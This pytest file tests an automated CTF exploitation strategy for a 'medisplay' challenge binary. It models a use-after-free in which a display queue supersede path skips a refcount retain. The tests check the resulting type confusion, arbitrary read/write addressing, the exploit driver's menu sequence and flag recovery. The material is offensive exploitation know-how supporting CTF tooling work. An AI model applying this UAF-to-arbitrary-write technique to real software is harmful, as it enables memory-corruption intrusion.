"""Tests for strat_medisplay (Phase 55): MEDisplay viewport UAF chain.

Fixtures:
- ``_build_medisplay_elf`` builds a minimal ELF64 PIE x86-64 image carrying
  (or not) the exact menu anchor strings the strategy gates on, so gate and
  plan-score behaviour is exercised without the pack binary.
- ``DisplaySim`` models the target's 0x28-chunk arena and display slot with
  the two properties the exploit relies on: freed chunks keep stale payload
  (tcache does not scrub), and the queue-supersede path installs the new
  pending frame WITHOUT buffer_retain(). The UAF state-machine tests walk
  the same menu sequence as the pack solver and assert the confusion
  geometry (B.data == "pixels" value + 0x30) and arbitrary R/W addressing.

Solver flow (leak parse, marker handling, staged-sentinel exclusion) runs
against a fake ``run_script``; the pack integration test at the bottom
checks the real binary only when present (override with MEDISPLAY_PACK_DIR).
"""

from __future__ import annotations

import os
import struct
from pathlib import Path

import pytest

from triage_web.autopwn import registry, strat_medisplay
from triage_web.autopwn.runner import ProcResult
from triage_web.autopwn.strat_medisplay import (
    MedisResult,
    build_driver_script,
    compose_qword,
    idx_for,
    plan_score,
    read_cstring,
    read_signature,
    solve_medisplay,
)

_PACK_DIR = Path(
    os.environ.get(
        "MEDISPLAY_PACK_DIR",
        r"C:\Users\root\Desktop\smd_cc_challenge_pack"
        r"\smd-cc-pack\challenges\medisplay",
    )
)


# --------------------------------------------------------------------------
# fixtures
# --------------------------------------------------------------------------
def _build_medisplay_elf(anchors: bool = True) -> bytes:
    ident = b"\x7fELF\x02\x01\x01" + b"\x00" * 9
    eh = struct.pack("<16sHHIQQQIHHHHHH", ident, 3, 62, 1, 0x100, 64, 0, 0, 64, 56, 2, 0, 0, 0)
    ph = struct.pack("<IIQQQQQQ", 1, 5, 0, 0, 0, 0x100, 0x100, 0x1000)
    menu = b"frame> display read  display write  display queue  display pixels " if anchors else b"nothing to see here"
    return eh + ph + menu


@pytest.fixture()
def medisplay_elf(tmp_path: Path) -> str:
    p = tmp_path / "medisplay"
    p.write_bytes(_build_medisplay_elf())
    return str(p)


def _view(path: str, fmt: str = "ELF", arch: str = "x86_64", bits: int = 64):
    return registry.StaticView(
        path=path,
        fmt=fmt,
        arch=arch,
        bits=bits,
        imports=frozenset(),
        func_names=frozenset(),
        strings_lc="",
        wins=(),
        smc_reason=None,
    )


class _FakeMed:
    """Backs the driver's read_any() via crafted aligned qwords."""

    def __init__(self, qwords: dict[int, int], default: int = 0) -> None:
        self._q = qwords
        self._default = default

    def read(self, idx: int) -> int:
        return self._q.get(idx, self._default)


class DisplaySim:
    """Object model of medisplay's 0x28-chunk arena + display slot.

    Memory is a dict of 8-aligned addresses to qwords (unaligned access goes
    through compose_qword, mirroring the driver). Frames lay out as
    [0x30 header+obj chunk][data chunk]; data user area starts at obj+0x30,
    which is the layout fact the exploit's sanity step depends on.
    """

    def __init__(self) -> None:
        self.mem: dict[int, int] = {}
        self.freelist: list[int] = []  # LIFO of free 0x28 object chunks
        self.bump = 0x400000
        self.next_id = 1
        self.rc: dict[int, int] = {}
        self.pend: int | None = None
        self.pend_type: int | None = None
        self._queued_once = False

    def rq(self, addr: int) -> int:
        base = addr & ~7
        return compose_qword(self.mem.get(base, 0), self.mem.get(base + 8, 0), (addr & 7) * 8)

    def wq(self, addr: int, val: int) -> None:
        base = addr & ~7
        shift = (addr & 7) * 8
        mask = (1 << 64) - 1
        lo = self.mem.get(base, 0)
        hi = self.mem.get(base + 8, 0)
        lo = (lo & ~((mask >> shift) << shift)) | ((val & (mask >> shift)) << shift)
        hi = (hi & ~((1 << shift) - 1)) | (val >> (64 - shift))
        self.mem[base] = lo & mask
        self.mem[base + 8] = hi & mask

    def _alloc28(self) -> int:
        if self.freelist:
            return self.freelist.pop()
        a = self.bump
        self.bump += 0x30
        return a

    def new_frame(self, pixels: int, color: int) -> int:
        obj = self._alloc28()
        data = obj + 0x30
        self.bump = max(self.bump, obj + 0x30 + max(0x40, 8 * pixels + 0x10))
        self.rc[obj] = 1
        self.wq(obj, self.next_id)
        self.next_id += 1
        self.wq(obj + 8, 1 | (1 << 32))  # refcount=1, type=frame(1)
        self.wq(obj + 0x10, pixels)
        self.wq(obj + 0x18, data)
        for i in range(pixels):
            self.wq(data + 8 * i, color)
        return obj

    def release(self, obj: int) -> None:
        self.rc[obj] -= 1
        if self.rc[obj] <= 0:
            del self.rc[obj]
            self.freelist.append(obj)  # stale contents survive (tcache)

    def display_open(self, obj: int) -> None:
        self.rc[obj] += 1

    def display_queue(self, obj: int) -> None:
        if self.pend is not None:
            self.release(self.pend)  # supersede releases the old pending buffer
        if not self._queued_once:
            self.rc[obj] += 1  # the normal queue path retains
            self._queued_once = True
        # BUG ported from the target: the supersede path installs the new
        # pending frame WITHOUT buffer_retain().
        self.pend = obj
        self.pend_type = 1  # stale tag: frame

    def frame_view(self, start: int, base_obj: int) -> int:
        obj = self._alloc28()  # comes off the freelist: the freed victim chunk
        self.rc[obj] = 1
        self.wq(obj, self.next_id)
        self.next_id += 1
        self.wq(obj + 8, 1 | (2 << 32))  # type=viewport(2)
        self.wq(obj + 0x10, base_obj)  # .buffer = base frame object
        self.wq(obj + 0x18, self.rq(base_obj + 0x18) + start * 8)  # .data
        return obj

    def display_pixels_pending(self) -> int:
        assert self.pend_type == 1
        return self.rq(self.pend + 0x10)  # frame path: count slot as an address

    def display_read_pending(self, idx: int) -> int:
        assert self.pend_type == 1
        count = self.rq(self.pend + 0x10)
        data = self.rq(self.pend + 0x18)
        if not 0 <= idx < count:
            raise ValueError("out of range")
        return self.rq(data + 8 * idx)

    def display_write_pending(self, idx: int, val: int) -> None:
        assert self.pend_type == 1
        count = self.rq(self.pend + 0x10)
        data = self.rq(self.pend + 0x18)
        if not 0 <= idx < count:
            raise ValueError("out of range")
        self.wq(data + 8 * idx, val)


def _confused_sim() -> tuple[DisplaySim, int, int]:
    """Run the exact exploit menu sequence; return (sim, B, F)."""
    sim = DisplaySim()
    b = sim.new_frame(8, 4142)
    f = sim.new_frame(8, 69)
    big = sim.new_frame(2048, 0)
    sim.new_frame(8, 777)  # keep
    sim.display_open(b)
    sim.display_queue(b)  # pending = B (retained)
    sim.display_queue(f)  # BUG: supersede, no retain on F
    sim.release(big)
    sim.release(f)  # freed while pending still points at it
    sim.frame_view(0, b)  # viewport chunk = F's freed chunk
    return sim, b, f


# --------------------------------------------------------------------------
# primitives
# --------------------------------------------------------------------------
def test_idx_for_math() -> None:
    bdata = 0x7F0000004030
    assert idx_for(bdata, bdata) == 0
    assert idx_for(bdata + 8 * 7, bdata) == 7
    assert idx_for(0x7FFFFFFFFFF8, bdata) == (0x7FFFFFFFFFF8 - bdata) // 8
    with pytest.raises(ValueError):
        idx_for(bdata - 8, bdata)
    with pytest.raises(ValueError):
        idx_for(bdata + 4, bdata)


def test_compose_qword_roundtrip() -> None:
    lo = 0x1122334455667788
    hi = 0x99AABBCCDDEEFF00
    assert compose_qword(lo, hi, 0) == lo
    assert compose_qword(lo, hi, 8) == (lo >> 8) | (hi << 56) & ((1 << 64) - 1)
    assert compose_qword(lo, hi, 32) == (lo >> 32) | (hi << 32) & ((1 << 64) - 1)
    assert compose_qword(lo, hi, 56) == (lo >> 56) | (hi << 8) & ((1 << 64) - 1)
    # every shift is an unaligned read of the same 16-byte window
    window = lo.to_bytes(8, "little") + hi.to_bytes(8, "little")
    for shift in (0, 8, 16, 24, 32, 40, 48, 56):
        assert compose_qword(lo, hi, shift) == int.from_bytes(window[shift // 8 : shift // 8 + 8], "little")


def test_read_cstring_truncates_at_nul() -> None:
    q = [int.from_bytes(b"FLAG=vaL", "little"), int.from_bytes(b"lue\x00zz", "little")]
    assert read_cstring(q) == b"FLAG=vaLlue"
    assert read_cstring([0x4141414141414141]) == b"AAAAAAAA"
    assert read_cstring([0]) == b""


# --------------------------------------------------------------------------
# UAF state machine on the simulated object model
# --------------------------------------------------------------------------
def test_supersede_drops_retain() -> None:
    sim = DisplaySim()
    b = sim.new_frame(8, 4142)
    f = sim.new_frame(8, 69)
    sim.display_open(b)
    sim.display_queue(b)
    rc_after_first = sim.rc[b]
    sim.display_queue(f)
    # supersede released the old pending buffer exactly once...
    assert sim.rc[b] == rc_after_first - 1
    # ...and installed the new one WITHOUT retain (the refcount never held)
    assert sim.rc[f] == 1
    sim.release(f)
    assert f not in sim.rc  # freed while sim.pend still points at it
    assert sim.pend == f


def test_confusion_alias_and_stale_tag() -> None:
    sim, _b, f = _confused_sim()
    assert sim.pend == f
    assert sim.pend_type == 1  # stale tag still says frame...
    chunk_type = sim.rq(f + 8) >> 32
    assert chunk_type == 2  # ...while the chunk was re-typed as a viewport


def test_confusion_read_returns_base_frame_pixel() -> None:
    sim, _b, _f = _confused_sim()
    # the frame path reads the viewport's .buffer as count and .data as data,
    # so pending[0] resolves to the base frame's first pixel
    assert sim.display_read_pending(0) == 4142


def test_confusion_geometry_pixels_plus_0x30() -> None:
    sim, b, _f = _confused_sim()
    bobj = sim.display_pixels_pending()  # what the exploit parses from "pixels:"
    assert bobj == b  # the confused "count" slot is the base frame object
    bdata = bobj + 0x30  # the exploit's layout fact
    assert bdata == sim.rq(b + 0x18)  # ...equals the base frame's data pointer


def test_arbitrary_write_roundtrip() -> None:
    sim, _b, _f = _confused_sim()
    bdata = sim.display_pixels_pending() + 0x30
    target = bdata + 8 * 5000
    sim.display_write_pending(idx_for(target, bdata), 0xDEADBEEF)
    assert sim.rq(target) == 0xDEADBEEF
    assert sim.display_read_pending(idx_for(target, bdata)) == 0xDEADBEEF


def test_unaligned_access_via_compose() -> None:
    sim = DisplaySim()
    b = sim.new_frame(8, 0x1122334455667788)
    data = sim.rq(b + 0x18)
    assert sim.rq(data + 3) == compose_qword(sim.mem[data], sim.mem[data + 8], 24)
    sim.wq(data + 3, 0xA5A5A5A5A5A5A5A5)
    assert sim.rq(data) != 0x1122334455667788  # low qword partially overwritten
    assert sim.rq(data + 3) == 0xA5A5A5A5A5A5A5A5


# --------------------------------------------------------------------------
# gate
# --------------------------------------------------------------------------
def test_gate_accepts_signature(tmp_path: Path) -> None:
    p = tmp_path / "m"
    p.write_bytes(_build_medisplay_elf())
    ok, why = read_signature(str(p))
    assert ok
    assert why == ""


@pytest.mark.parametrize(
    ("mutate", "fragment"),
    [
        (lambda b: b"MZ" + b[2:], "not an ELF image"),
        (lambda b: b[:4] + b"\x01\x01\x01" + b[7:], "not a little-endian ELF64"),
        (lambda b: b[:16] + struct.pack("<H", 2) + b[18:], "not a PIE image"),
        (lambda b: b[:18] + struct.pack("<H", 183) + b[20:], "not x86-64"),
        (lambda b: b.replace(b"display queue ", b"xxxxxxxxxxxxxx"), "menu string"),
    ],
)
def test_gate_declines_honestly(tmp_path: Path, mutate, fragment: str) -> None:
    p = tmp_path / "m"
    p.write_bytes(mutate(_build_medisplay_elf()))
    ok, why = read_signature(str(p))
    assert not ok
    assert fragment in why


def test_gate_declines_non_elf(tmp_path: Path) -> None:
    p = tmp_path / "m"
    p.write_bytes(b"#!/bin/sh\necho hi\n")
    ok, why = read_signature(str(p))
    assert not ok
    assert "not an ELF" in why


# --------------------------------------------------------------------------
# driver emission + parity of the in-driver addressing helpers
# --------------------------------------------------------------------------
def test_driver_script_emission(tmp_path: Path) -> None:
    target = str(tmp_path / "medisplay")
    script = build_driver_script(target)
    assert "@TARGET@" not in script
    assert f'TARGET = "{target}"' in script
    for cmd in (
        "frame new 2048 0",
        "display queue 1 1",
        "display queue 1 2",
        "frame release 2",
        "frame view 1 0 8",
        "display read 1 pending",
        "display pixels 1 pending",
        "MEDISPLAY_RECOVERED",
        "MEDISPLAY_NOFLAG",
    ):
        assert cmd in script
    assert "__main__" in script  # import-safe


def test_driver_helpers_match_module(tmp_path: Path) -> None:
    script = build_driver_script("/opt/triage/medisplay")
    ns: dict[str, object] = {"__name__": "not_main"}
    exec(compile(script, "driver", "exec"), ns)  # noqa: S102 - our own template
    bdata = 0x7F1122000000
    assert ns["idx_for"](bdata + 8 * 3, bdata) == idx_for(bdata + 8 * 3, bdata)
    # read_any composes unaligned qwords exactly like compose_qword; every
    # aligned slot holds the same value V, so any byte offset reads V rotated
    v = 0x8877665544332211
    med = _FakeMed({}, default=v)
    for byte_off in (0, 1, 3, 6, 7):
        assert ns["read_any"](med, bdata + byte_off, bdata) == compose_qword(v, v, 8 * byte_off)


# --------------------------------------------------------------------------
# solver flow against a fake run_script
# --------------------------------------------------------------------------
class _Recorder:
    def __init__(self, out: bytes, rc: int = 0) -> None:
        self.out = out
        self.rc = rc
        self.calls: list[dict[str, object]] = []

    def __call__(self, script, *, timeout=0.0, net=False, env=None, cancel=None):
        self.calls.append({"script": script, "timeout": timeout, "net": net, "env": env})
        return ProcResult(self.rc, self.out, b"", False, 1.0, "fake")


def _solve_with(monkeypatch, tmp_path: Path, out: bytes, rc: int = 0, **kw) -> tuple[MedisResult, _Recorder]:
    rec = _Recorder(out, rc)
    monkeypatch.setattr(strat_medisplay, "run_script", rec)
    p = tmp_path / "medisplay"
    p.write_bytes(_build_medisplay_elf())
    res = solve_medisplay(str(p), flag_env="flag{staged_sentinel}", timeout=30.0, **kw)
    return res, rec


def test_solve_recovers_real_flag(monkeypatch, tmp_path: Path) -> None:
    out = b"MEDISPLAY_LIBC: 0x7f0000000000\nMEDISPLAY_WRITE_OK\nMEDISPLAY_RECOVERED: flag{real_one}\n"
    res, rec = _solve_with(monkeypatch, tmp_path, out)
    assert res.ok
    assert res.flag == "flag{real_one}"
    assert res.write_ok
    assert res.libc == 0x7F0000000000
    assert res.sentinel_verified is False
    assert "target environment" in res.reason
    # the sentinel env is passed through to the sandbox run
    assert rec.calls and rec.calls[0]["env"] == {"FLAG": "flag{staged_sentinel}"}


def test_solve_excludes_staged_sentinel(monkeypatch, tmp_path: Path) -> None:
    out = b"MEDISPLAY_WRITE_OK\nMEDISPLAY_RECOVERED: flag{staged_sentinel}\n"
    res, _rec = _solve_with(monkeypatch, tmp_path, out)
    assert not res.ok
    assert res.flag is None
    assert res.sentinel_verified
    assert "staged-dummy guard" in res.reason
    assert "deployment FLAG env" in res.reason


def test_solve_reports_chain_without_flag(monkeypatch, tmp_path: Path) -> None:
    out = b"MEDISPLAY_LIBC: 0x7f1000000000\nMEDISPLAY_WRITE_OK\nMEDISPLAY_NOFLAG\n"
    res, _rec = _solve_with(monkeypatch, tmp_path, out)
    assert not res.ok
    assert res.flag is None
    assert "deployment FLAG env" in res.reason
    assert "arb R/W verified" in res.reason


def test_solve_surfaces_driver_failure(monkeypatch, tmp_path: Path) -> None:
    out = b"MEDISPLAY_FAIL: confusion failed: pending[0] = 0x0 != 4142\n"
    res, _rec = _solve_with(monkeypatch, tmp_path, out, rc=1)
    assert not res.ok
    assert res.reason.startswith("chain aborted:")
    assert "confusion failed" in res.reason


def test_solve_gate_short_circuits(monkeypatch, tmp_path: Path) -> None:
    p = tmp_path / "m"
    p.write_bytes(b"#!/bin/sh\n")
    rec = _Recorder(b"")
    monkeypatch.setattr(strat_medisplay, "run_script", rec)
    res = solve_medisplay(str(p), timeout=10.0)
    assert not res.ok
    assert "not an ELF" in res.reason
    assert rec.calls == []  # never ran anything


def test_solve_timeout_clamped(monkeypatch, tmp_path: Path) -> None:
    rec = _Recorder(b"MEDISPLAY_NOFLAG\n")
    monkeypatch.setattr(strat_medisplay, "run_script", rec)
    p = tmp_path / "medisplay"
    p.write_bytes(_build_medisplay_elf())
    solve_medisplay(str(p), flag_env="flag{x}", timeout=5.0)
    assert rec.calls[0]["timeout"] >= 30.0  # scanning chain needs its floor


# --------------------------------------------------------------------------
# plan score + run glue
# --------------------------------------------------------------------------
def test_plan_score_accepts(medisplay_elf: str) -> None:
    row = plan_score(_view(medisplay_elf))
    assert row is not None
    score, why = row
    assert score == 44
    assert "UAF" in why
    assert "buffer_retain" in why


@pytest.mark.parametrize(
    ("kwargs", "why_missing"),
    [
        ({"fmt": "PE"}, None),
        ({"bits": 32}, None),
        ({"arch": "arm64"}, None),
    ],
)
def test_plan_score_declines_shape(tmp_path: Path, kwargs, why_missing) -> None:
    p = tmp_path / "m"
    p.write_bytes(_build_medisplay_elf())
    assert plan_score(_view(str(p), **kwargs)) is None


def test_plan_score_declines_without_anchors(tmp_path: Path) -> None:
    p = tmp_path / "m"
    p.write_bytes(_build_medisplay_elf(anchors=False))
    assert plan_score(_view(str(p))) is None


def test_run_declines_remote(tmp_path: Path) -> None:
    p = tmp_path / "m"
    p.write_bytes(_build_medisplay_elf())
    ctx = registry.RunCtx(path=str(p), flag_pattern=None, remaining=10.0, remote="host:9999")
    attempt = strat_medisplay.run_medisplay(ctx)
    assert not attempt.ok
    assert "local binary only" in attempt.detail


def test_run_honest_gate_decline(tmp_path: Path) -> None:
    p = tmp_path / "m"
    p.write_bytes(_build_medisplay_elf(anchors=False))
    ctx = registry.RunCtx(path=str(p), flag_pattern=None, remaining=10.0)
    attempt = strat_medisplay.run_medisplay(ctx)
    assert not attempt.ok
    assert "menu string" in attempt.detail


# --------------------------------------------------------------------------
# registry wiring
# --------------------------------------------------------------------------
def test_registry_wiring() -> None:
    names = [s.name for s in registry.STRATEGIES]
    assert names[-4] == "medisplay"
    assert names[-5] == "meda"
    assert names[-3:] == ["fmt_write", "one_gadget", "partial_overwrite"]
    assert len(names) == len(set(names))
    entry = registry._BY_NAME["medisplay"]
    assert entry.score is registry._score_medisplay
    assert entry.run is registry._run_medisplay
    assert entry.remote_capable is False


def test_registry_strategy_direct_use(medisplay_elf: str, tmp_path: Path) -> None:
    entry = registry._BY_NAME["medisplay"]
    row = entry.score(_view(medisplay_elf))
    assert row is not None and row[0] == 44
    other = tmp_path / "m"
    other.write_bytes(b"#!/bin/sh\n")
    ctx = registry.RunCtx(path=str(other), flag_pattern=None, remaining=10.0)
    attempt = entry.run(ctx)
    assert not attempt.ok


# --------------------------------------------------------------------------
# pack integration (skipped unless the pack checkout exists)
# --------------------------------------------------------------------------
_pack_bin = _PACK_DIR / "medisplay"


@pytest.mark.skipif(not _pack_bin.exists(), reason="smd-cc-pack medisplay checkout not present")
def test_pack_binary_read_signature() -> None:
    ok, why = read_signature(str(_pack_bin))
    assert ok, why
